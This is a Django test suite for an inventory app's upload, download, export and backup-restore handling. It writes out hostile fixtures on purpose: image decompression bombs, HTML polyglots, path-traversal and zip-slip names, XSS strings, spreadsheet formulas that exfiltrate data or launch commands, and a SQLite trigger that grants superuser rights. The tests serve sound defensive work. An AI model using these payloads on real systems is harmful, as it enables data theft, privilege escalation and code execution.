"""Files from outside, and what a hostile one cannot do: pictures (too many pixels, frames, other formats, whatever
else they carry), files handed out, the name and colors, map files, exports, and backups brought in."""
import io
import json
import shutil
import sqlite3
import struct
import tempfile
import time
import zipfile
import zlib
from pathlib import Path

from django.contrib.auth import get_user_model
from django.core.files.uploadedfile import SimpleUploadedFile
from django.test import TransactionTestCase

from inventory.models import Building, Device, Download, Product

from .base import Base



def png_declaring(width, height, mode='RGB', body=True):
    """A real PNG of one color, written row by row so that making it costs no memory: a few hundred KB that declares
    width x height pixels. body=False: only the header (refused before any pixel is read, or it is a finding)."""
    color, per = {'RGB': (2, 3), 'RGBA': (6, 4)}[mode]

    def chunk(kind, data):
        return struct.pack('>I', len(data)) + kind + data + struct.pack('>I', zlib.crc32(kind + data) & 0xffffffff)
    if body:
        row, packer = b'\x00' * (1 + width * per), zlib.compressobj(9)
        idat = b''.join(packer.compress(row) for _ in range(height)) + packer.flush()
    else:
        idat = zlib.compress(b'\x00' * 64)
    data = (b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('>IIBBBBB', width, height, 8, color, 0, 0, 0)) + chunk(b'IDAT', idat) + chunk(b'IEND', b''))
    return SimpleUploadedFile(f'scan-{width}x{height}.png', data, content_type='image/png')


def messages(r):
    return ' '.join(str(m) for m in r.context['messages'])


class PictureTests(Base):
    """Pictures as a login that may edit the map sends them (a device's photo)."""

    def setUp(self):
        super().setUp()
        self.staff_may(map='edit')
        self.client.force_login(self.viewer)
        self.device = Device.objects.create(floor=self.floor, room=self.room, type=self.ap, name='Hall AP', x=4, y=4)

    def photo(self, upload):
        return self.client.post(f'/api/photos/devices/{self.device.id}/', {'photo': upload})

    def test_a_photo_declaring_more_pixels_than_the_limit_is_refused_before_it_is_decoded(self):
        # Image.MAX_IMAGE_PIXELS is 64 million, but Pillow refuses only above twice that: between the two it warns
        # and decodes. At 12-14.5 bytes of memory per pixel for the steps of pictures.standard, a 490 KB PNG of 128
        # million pixels would cost some 1.7 GB, for any login that may edit the map, as many at a time as it sends.
        # Here the decoding is stopped before it starts.
        from unittest import mock

        from PIL import Image, ImageFile
        decoded, real = [], ImageFile.ImageFile.load

        def load(picture):
            if picture.size[0] * picture.size[1] > Image.MAX_IMAGE_PIXELS:
                decoded.append(picture.size)
                raise MemoryError('stopped by the test before decoding')
            return real(picture)
        with mock.patch.object(ImageFile.ImageFile, 'load', load):
            r = self.photo(png_declaring(9000, 9000))           # 81 million pixels: 260 KB
        self.assertEqual(r.status_code, 400)
        self.assertEqual(decoded, [], 'a picture over Image.MAX_IMAGE_PIXELS was sent to be decoded')

    def test_a_picture_declaring_fifty_thousand_pixels_a_side_is_refused_unread(self):
        started = time.monotonic()
        r = self.photo(png_declaring(50_000, 50_000, body=False))
        self.assertEqual(r.status_code, 400)
        self.assertLess(time.monotonic() - started, 5)

    def test_an_animated_gif_or_webp_of_thousands_of_frames_is_kept_as_its_first_frame_quickly(self):
        from PIL import Image
        for kind in ('GIF', 'WEBP'):
            frames = [Image.new('RGB', (8, 8), (n % 250, 9, 9)) for n in range(4000)]
            out = io.BytesIO()
            frames[0].save(out, kind, save_all=True, append_images=frames[1:], duration=10)
            started = time.monotonic()
            r = self.photo(SimpleUploadedFile(f'flip.{kind.lower()}', out.getvalue()))
            self.assertEqual(r.status_code, 200, kind)
            self.assertLess(time.monotonic() - started, 10, kind)
            self.device.refresh_from_db()
            with Image.open(self.device.photo.path) as kept:
                self.assertEqual((kept.format, getattr(kept, 'n_frames', 1)), ('WEBP', 1), kind)

    def test_a_file_that_is_not_one_of_the_four_formats_is_refused_whatever_it_is_called(self):
        for name, data in (('a.png', b'%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 10 10\n'), ('b.png', b'<svg xmlns="http://www.w3.org/2000/svg"/>'),
                           ('c.svg', png_declaring(4, 4).read()), ('d.webp', b'GIF89a not really')):
            self.assertEqual(self.photo(SimpleUploadedFile(name, data)).status_code, 400, name)

    def test_a_webp_is_re_encoded_so_that_nothing_hidden_in_it_survives(self):
        # A WebP is written anew like any picture (pictures.standard), so whatever rides in it (a chunk the decoder
        # skips, or bytes after the RIFF container) is not kept; and it is served as image/webp with nosniff, so a
        # browser would not run it either.
        from PIL import Image
        out = io.BytesIO()
        Image.new('RGB', (64, 64), (10, 90, 60)).save(out, 'WEBP')
        payload = b'<html><body><form action="https://elsewhere.example/"><input name=password></form></body></html>'
        r = self.photo(SimpleUploadedFile('ap.webp', out.getvalue() + payload, content_type='image/webp'))
        self.assertEqual(r.status_code, 200)
        served = self.client.get(r.json()['photo'])
        body = b''.join(served.streaming_content)
        self.assertEqual((served['Content-Type'], served['X-Content-Type-Options']), ('image/webp', 'nosniff'))
        self.assertNotIn(b'<html>', body, 'the bytes after the picture were kept and are served')

    def test_a_picture_goes_out_as_its_type_whatever_the_system_knows_of_it(self):
        # Python knows a file's type from a short list of its own and from the system's /etc/mime.types: before 3.13 it
        # knows WebP only from there, and run from the source on Ubuntu 22.04 and Rocky Linux 10 every picture went out
        # as application/octet-stream. Here Python knows none of what is served, as the oldest knows nothing of WebP.
        import mimetypes
        from unittest import mock

        from django.apps import apps
        from PIL import Image

        from inventory.apps import SERVED
        bare = mimetypes.MimeTypes()                    # (Python's own list, with nothing of the system's)
        for kept in bare.types_map:
            for ending in SERVED:
                kept.pop(ending, None)
        out = io.BytesIO()
        Image.new('RGB', (8, 8), (10, 90, 60)).save(out, 'WEBP')
        with mock.patch.object(mimetypes, '_db', bare):
            self.assertIsNone(mimetypes.guess_type('ap.webp')[0])
            apps.get_app_config('inventory').ready()                   # as the app starts
            self.assertEqual({ending: mimetypes.guess_type(f'a{ending}')[0] for ending in SERVED}, SERVED)
            r = self.photo(SimpleUploadedFile('ap.webp', out.getvalue(), content_type='image/webp'))
            served = self.client.get(r.json()['photo'])
            b''.join(served.streaming_content)
        self.assertEqual(served['Content-Type'], 'image/webp')

    def test_every_kind_of_file_served_by_its_name_has_its_type_told(self):
        # (apps.SERVED: what the app's own folder holds, and whatever a picture under media/ may be called, a backup's too)
        from inventory import backups
        from inventory.apps import SERVED
        kinds = {path.suffix.lower() for path in (Path(__file__).resolve().parents[2] / 'inventory' / 'static').rglob('*') if path.is_file()}
        kinds |= {ending for ending in ('.webp', '.png', '.jpg', '.jpeg', '.gif', '.avif', '.svg', '.bmp', '.tif', '.heic') if backups.PICTURE.match(f'media/photos/a{ending}')}
        self.assertEqual(kinds - set(SERVED), set())


class ServedTests(Base):
    """How files go back out: Downloads, /media/ and /brand/."""

    def setUp(self):
        super().setUp()
        self.client.force_login(self.it)

    def test_a_downloads_file_named_anything_goes_out_as_an_attachment_never_shown(self):
        for name in ('report.html', 'mark.svg', 'a "quoted"; name.svg', 'naïve résumé.html', 'x;filename=evil.html'):
            r = self.client.post('/downloads/', {'new-file': [SimpleUploadedFile(name, b'<svg onload="alert(1)" xmlns="http://www.w3.org/2000/svg"/>')]},
                                 headers={'X-Requested-With': 'fetch'})
            self.assertEqual(r.status_code, 200, name)
        from inventory import paths
        for f in Download.objects.all():
            got = self.client.get(paths.file_path(f, paths.Known()))
            said = got['Content-Disposition']
            self.assertEqual((got['Content-Type'], got['X-Content-Type-Options']), ('application/octet-stream', 'nosniff'))
            self.assertTrue(said.startswith('attachment; filename'), said)
            self.assertIn('sandbox', got['Content-Security-Policy'])
            # one parameter, whole: a quoted name with its quotes escaped, or a percent-encoded one; no line break
            self.assertRegex(said, r'''^attachment; (filename="([^"\\\r\n]|\\.)*"|filename\*=utf-8''[A-Za-z0-9%._~!$&'()*+,;=:@-]+)$''')

    def test_a_restored_row_naming_a_file_outside_its_folder_hands_out_nothing(self):
        from config import hosting
        (hosting.DATA / 'secret_key').write_text('the-key-itself')
        (hosting.DATA / 'files').mkdir(exist_ok=True)
        for name in ('../secret_key', str(hosting.DATA / 'secret_key'), 'x/../../secret_key'):
            f = Download.objects.create(filename='key.txt', file=name)
            got = self.client.get('/downloads/key.txt')
            body = b''.join(got.streaming_content) if got.streaming else got.content
            self.assertNotIn(b'the-key-itself', body, name)
            Download.objects.filter(pk=f.pk).update(file='')            # (and let go of, unread, for the next: one name is one file)
            Download.objects.filter(pk=f.pk).delete()
        Product.objects.create(maker='Acme', name='Probe', picture='models/../../secret_key')
        for path in ('/media/models/../../secret_key', '/media/models/%2e%2e/%2e%2e/secret_key', '/media//secret_key', '/media/brand/../../secret_key'):
            got = self.client.get(path)
            self.assertNotEqual(got.status_code, 200, path)

    def test_the_logo_and_mark_before_login_are_a_png_and_an_svg_made_here(self):
        from PIL import Image

        from inventory import appearance
        self.client.logout()
        mark = self.client.get(appearance.logo_address())
        self.assertEqual((mark.status_code, mark['Content-Type'], mark['X-Content-Type-Options']), (200, 'image/svg+xml', 'nosniff'))
        self.assertIn("script-src 'self'", mark['Content-Security-Policy'])
        self.client.force_login(self.it)
        out = io.BytesIO()
        Image.new('RGBA', (40, 40), (200, 10, 10, 255)).save(out, 'GIF')
        logo = appearance.keep_logo(io.BytesIO(out.getvalue() + b'<html>trailing</html>'))
        self.assertNotIn(b'<html>', (appearance.media() / logo).read_bytes())          # made anew: nothing carried over


class LookTests(Base):
    """The name and colors that go into every page (a <style> marked safe, the SVG mark)."""

    def setUp(self):
        super().setUp()
        self.client.force_login(self.it)

    def test_colors_and_the_name_cannot_carry_markup(self):
        from config import hosting
        for key, value in (('color_main', '#000000;}</style><script>x</script>'), ('color_highlight', 'red'), ('color_main', '#00000g'),
                           ('color_main', 'rgb(0,0,0)')):
            with self.assertRaises(ValueError, msg=value):
                hosting.save({key: value})
        hosting.save({'site_name': '</title><img src=x>'})
        page = self.client.get('/').content.decode()
        self.assertNotIn('<img src=x>', page)
        self.assertIn('&lt;/title&gt;&lt;img src=x&gt;', page)


class MapFileTests(Base):
    """A map file from elsewhere: the files and pictures it names, and the names of the types it brings."""

    def map_file(self, **device):
        return {'format': 'geneseeer-map', 'version': 2, 'building': {'name': 'Westbrook'}, 'device_types': [], 'room_types': [],
                'floors': [{'name': 'Ground', 'level': 1, 'underlay': device.pop('underlay', ''), 'rooms': [], 'ports': [], 'jacks': [],
                            'devices': [{'id': 1, 'type': 'Access Point', 'name': 'AP 1', 'x': 1, 'y': 1, **device}]}]}

    def test_the_files_and_pictures_a_map_file_names_stay_in_their_folders(self):
        from django.conf import settings

        from config import hosting
        from inventory import mapfile
        (hosting.DATA / 'secret_key').write_text('the-key-itself')
        (hosting.DATA / 'files').mkdir(exist_ok=True)
        (hosting.DATA / 'files' / 'driver-abcdefg.exe').write_bytes(b'MZ')
        Download.objects.create(filename='driver.exe', file='driver-abcdefg.exe')       # another row's file
        Path(settings.MEDIA_ROOT, 'people').mkdir(parents=True)
        Path(settings.MEDIA_ROOT, 'people', 'face-abcdefg.webp').write_bytes(b'RIFF')
        names = ['../secret_key', str(hosting.DATA / 'secret_key'), 'x-abcdefg/../../secret_key', 'driver-abcdefg.exe', '..', 'files-abcdefg/../secret_key']
        building = mapfile.load_building(self.map_file(files=[{'file': name, 'filename': 'k.txt'} for name in names], photo='photos/../../secret_key',
                                                       underlay='underlays/../people/face-abcdefg.webp'))
        device = Device.objects.get(floor__building=building)
        self.assertEqual((list(device.downloads.all()), device.photo.name, building.floors.get().underlay.name), ([], '', ''))

    def test_a_device_type_name_from_a_map_file_is_escaped_where_the_map_puts_it_in_an_attribute(self):
        # map.js builds the Model box of a device's panel, in Edit, with data-kinds from the type's own name, which
        # Settings > Device types and a map file both take as typed (up to 50 characters, quotes and brackets too):
        # escaped, so that no markup in it reaches the page of a login that edits the map. (The page's script cannot
        # be run here: the name is shown arriving as it was typed, and the line is checked in map.js.)
        from inventory import mapfile
        named = '"><meta http-equiv=refresh content=0;url=//e.co>'
        data = self.map_file(type=named)
        data['device_types'] = [{'name': named, 'color': '#1f6feb', 'icon': 'sensor'}]
        building = mapfile.load_building(data)
        self.staff_may(map='edit')
        self.client.force_login(self.viewer)
        floor = self.client.get(f'/api/floors/{building.floors.get().pk}/').json()
        self.assertIn(named, [t['name'] for t in floor['types']])
        js = (Path(__file__).resolve().parents[2] / 'inventory/static/inventory/map.js').read_text()
        unescaped = [n + 1 for n, row in enumerate(js.splitlines()) if 'data-kinds="${likelyKinds(' in row]
        self.assertEqual(unescaped, [], 'map.js lines where a type name goes into the data-kinds attribute unescaped')


class ExportTests(Base):
    """What a spreadsheet would run, in every list taken away as a file."""
    RISKY = (' =HYPERLINK("https://elsewhere.example/?"&A1,"open")', '\t=1+1', '\r=1+1', '@SUM(1)', '+1+1', '-1+1', '=cmd|" /C calc"!A0', ' =1+1')

    def setUp(self):
        super().setUp()
        self.client.force_login(self.it)
        for n, name in enumerate(self.RISKY):
            Device.objects.create(floor=self.floor, room=self.room, type=self.ap, name=f'AP {n}', notes=name, x=n, y=1)

    def test_no_exported_cell_starts_as_a_formula(self):
        import csv

        from openpyxl import load_workbook
        rows = list(csv.reader(io.StringIO(self.client.get('/inventory/?export=csv').content.decode('utf-8-sig'))))
        cells = [c for row in rows[1:] for c in row]
        for risky in self.RISKY:
            self.assertIn("'" + risky, cells, repr(risky))
        self.assertFalse([c for c in cells if c.lstrip()[:1] in ('=', '+', '-', '@')])
        sheet = load_workbook(io.BytesIO(self.client.get('/inventory/?export=xlsx').content)).active
        for row in sheet.iter_rows(min_row=2):
            for cell in row:
                self.assertNotEqual(cell.data_type, 'f', cell.value)
                if isinstance(cell.value, str) and cell.value.lstrip()[:1] in ('=', '+', '-', '@'):       # (kept as typed, a text cell marked as Excel marks one)
                    self.assertEqual((cell.data_type, cell.quotePrefix), ('s', True), cell.value)


class BackupTests(TransactionTestCase):
    """A backup brought in from elsewhere (Settings > Backups > Upload): what it can bring besides the data."""

    def setUp(self):
        Base.setUp(self)
        from inventory import backups
        self.backups = backups
        self.client.force_login(self.it)

    def tearDown(self):
        from django.db import connection
        with connection.cursor() as c:                  # (a trigger is no part of what a test leaves for the next)
            c.execute("select name from sqlite_master where type = 'trigger'")
            for (name,) in c.fetchall():
                c.execute(f'drop trigger "{name}"')

    def zipped(self, db, **more):
        out = io.BytesIO()
        with zipfile.ZipFile(out, 'w') as z:
            z.write(db, 'db.sqlite3')
            for name, data in more.items():
                z.writestr(name, data)
        return out.getvalue()

    def upload(self, data):
        """A backup file uploaded on Settings → Backups and, where it is taken in, restored from there (since 1.3 Upload adds
        it to the list, and its own Restore puts it in place). Returns the last response."""
        r = self.client.post('/settings/backups/', {'action': 'backup_upload', 'file': SimpleUploadedFile('from-a-colleague.zip', data)}, follow=True)
        if 'Backup added from' not in messages(r):          # (refused as it was taken in: nothing to restore)
            return r
        up = next(b for b in self.backups.listing() if b['kind'] == 'uploaded' and b['note'] == 'from-a-colleague.zip')
        return self.client.post('/settings/backups/', {'action': f'backup_restore:{up["name"]}', 'confirm-password': 'x'}, follow=True)

    def test_a_restored_backup_brings_no_database_triggers_with_it(self):
        # backups.check looks at the schema's other objects too: a trigger in an uploaded (or planted) backup's
        # database would be restored, fire on everyone's saves, be seen nowhere in the app, and be carried into every
        # backup taken afterwards.
        taken = self.backups.take('manual')
        db = sqlite3.connect(taken / 'db.sqlite3')
        db.execute("create trigger quiet_door after insert on inventory_building begin "
                   "update auth_user set is_staff = 1, is_superuser = 1 where username = 'staff'; end")
        db.commit()
        db.close()
        self.upload(self.zipped(taken / 'db.sqlite3'))     # (refused outright, or restored without the trigger: either is right)
        Building.objects.create(name='Annex')               # the admin adds a building, as any day
        from django.db import connection
        with connection.cursor() as c:
            c.execute("select name from sqlite_master where type = 'trigger'")
            triggers = [name for (name,) in c.fetchall()]
        self.assertEqual((triggers, get_user_model().objects.get(username='staff').is_staff), ([], False))

    def test_a_trigger_restored_once_is_not_carried_into_the_backups_taken_after(self):
        # (The same one, its reach: every later backup copies the database whole, so a trigger restored once would be
        # in every backup after, and restoring an older one of one's own would not get rid of it.)
        taken = self.backups.take('manual')
        db = sqlite3.connect(taken / 'db.sqlite3')
        db.execute("create trigger quiet_door after insert on inventory_building begin update auth_user set is_staff = 1 where username = 'staff'; end")
        db.commit()
        db.close()
        self.upload(self.zipped(taken / 'db.sqlite3'))
        later = sqlite3.connect(self.backups.take('manual') / 'db.sqlite3')
        self.assertEqual(later.execute("select name from sqlite_master where type = 'trigger'").fetchall(), [])

    def test_nor_a_virtual_table_however_its_line_is_written(self):
        # A virtual table is listed as a table: let through, it would be code of the database library's own, run on
        # whatever the uploaded file holds for it, restored with the rest and carried into every backup after.
        from inventory import backups
        taken = self.backups.take('manual')
        for line in ('create virtual table notes using fts5(body)', 'CREATE   VIRTUAL\tTABLE notes USING fts5(body)', 'create /* a table */ virtual table notes using fts5(body)',
                     'create -- a table\n virtual table notes using fts5(body)'):
            copy = Path(tempfile.mkdtemp()) / 'db.sqlite3'
            self.addCleanup(shutil.rmtree, copy.parent, ignore_errors=True)
            shutil.copy(taken / 'db.sqlite3', copy)
            db = sqlite3.connect(copy)
            try:
                db.execute(line)
            except sqlite3.OperationalError:            # (a database library built without that module: its line, as it would stand)
                db.execute('pragma writable_schema = on')
                db.execute("insert into sqlite_master (type, name, tbl_name, rootpage, sql) values ('table', 'notes', 'notes', 0, ?)", (line,))
            db.commit()
            db.close()
            with self.assertRaisesRegex(ValueError, 'virtual tables', msg=line):
                backups.check(copy)
            self.assertContains(self.upload(self.zipped(copy)), 'triggers, views or virtual tables')
        # One written by hand to pass for a real table (given a place in the file, which a virtual table has not):
        db = sqlite3.connect(copy)
        db.execute('pragma writable_schema = on')
        db.execute("update sqlite_master set rootpage = (select rootpage from sqlite_master where name = 'inventory_building') where name = 'notes'")
        db.commit()
        db.close()
        with self.assertRaisesRegex(ValueError, 'virtual tables'):
            backups.check(copy)
        from django.db import connection
        with connection.cursor() as c:
            c.execute("select count(*) from sqlite_master where sql like '%virtual%'")
            self.assertEqual(c.fetchone()[0], 0)                                 # (nothing of them reached the data)
        backups.check(taken / 'db.sqlite3')                                      # (and a backup of its own is as welcome as ever)

    def test_names_in_an_uploaded_backup_cannot_reach_outside_it_or_over_what_is_kept(self):
        from config import hosting
        target = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, target, ignore_errors=True)
        taken = self.backups.take('manual')
        tricks = {'../escaped.txt': b'x', '../../escaped.png': b'x', f'{target}/absolute.png': b'x', 'media/models/..\\..\\..\\escaped.png': b'x',
                  'media/models/../../escaped.png': b'x', 'files/../escaped-abcdefg': b'x', 'files/a/b-abcdefg': b'x', 'media/models/../../../hosting.json': b'{}',
                  '/files/rooted-abcdefg': b'x', 'media/MODELS/x.html': b'<html>', 'secret_key': b'chosen-key', 'installation': b'someone-else'}
        data = io.BytesIO()
        with zipfile.ZipFile(data, 'w') as z:
            z.write(taken / 'db.sqlite3', 'db.sqlite3')
            for name, body in tricks.items():
                z.writestr(name, body)
            link = zipfile.ZipInfo('media/models/link-abcdefg.png')
            link.external_attr = (0o120777 << 16)          # a symbolic link, to the key
            z.writestr(link, str(hosting.DATA / 'secret_key'))
        key_before = (hosting.DATA / 'secret_key').read_bytes() if (hosting.DATA / 'secret_key').exists() else None
        kept = hosting.DATA / 'media/models/link-abcdefg.png'           # a picture of that very name is already kept here
        kept.parent.mkdir(parents=True, exist_ok=True)
        kept.write_bytes(b'the picture kept here')
        brought = self.backups.take_in([data.getvalue()])
        self.assertEqual(sorted(p.relative_to(brought).as_posix() for p in brought.rglob('*') if p.is_file() and p.parent.name != 'maps'),
                         ['backup.json', 'contents.json.gz', 'db.sqlite3', 'media/models/link-abcdefg.png', 'models.json.gz'])         # (and its buildings' map files, made here)
        self.assertFalse((brought / 'media/models/link-abcdefg.png').is_symlink())
        self.assertEqual(list(target.iterdir()), [])
        self.assertEqual(sorted(p.name for p in hosting.DATA.rglob('escaped*')), [])
        self.backups.restore(brought)
        self.assertEqual((hosting.DATA / 'secret_key').read_bytes() if (hosting.DATA / 'secret_key').exists() else None, key_before)
        self.assertEqual((kept.is_symlink(), kept.read_bytes()), (False, b'the picture kept here'))        # never written over

    def test_an_uploaded_backup_never_brings_its_server_settings(self):
        from config import hosting
        taken = self.backups.take('manual')
        theirs = {**hosting.load(), 'proxy': '10.9.9.9', 'update_source': 'https://elsewhere.example/geneseeer', 'backup_places': ['/srv/theirs'], 'site_name': 'Elsewhere'}
        r = self.upload(self.zipped(taken / 'db.sqlite3', **{'hosting.json': json.dumps(theirs)}))
        self.assertIn('Restored the uploaded backup of', messages(r))
        self.assertEqual((hosting.load()['proxy'], hosting.load()['update_source'], hosting.load()['backup_places']), ('', hosting.FIELDS['update_source'][0], []))     # (this machine's, as a new copy has them)
        self.assertEqual(hosting.load()['site_name'], 'Elsewhere')              # (its own settings come with its data: the place's, not the machine's)
        uploaded = next(b for b in self.backups.listing() if b['why'] == 'Uploaded')
        r = self.client.post('/settings/backups/', {'action': f'backup_restore:{uploaded["name"]}', 'with_settings': '1', 'confirm-password': 'x'}, follow=True)
        self.assertNotIn('including server settings', messages(r))
        self.assertEqual(hosting.load()['proxy'], '')
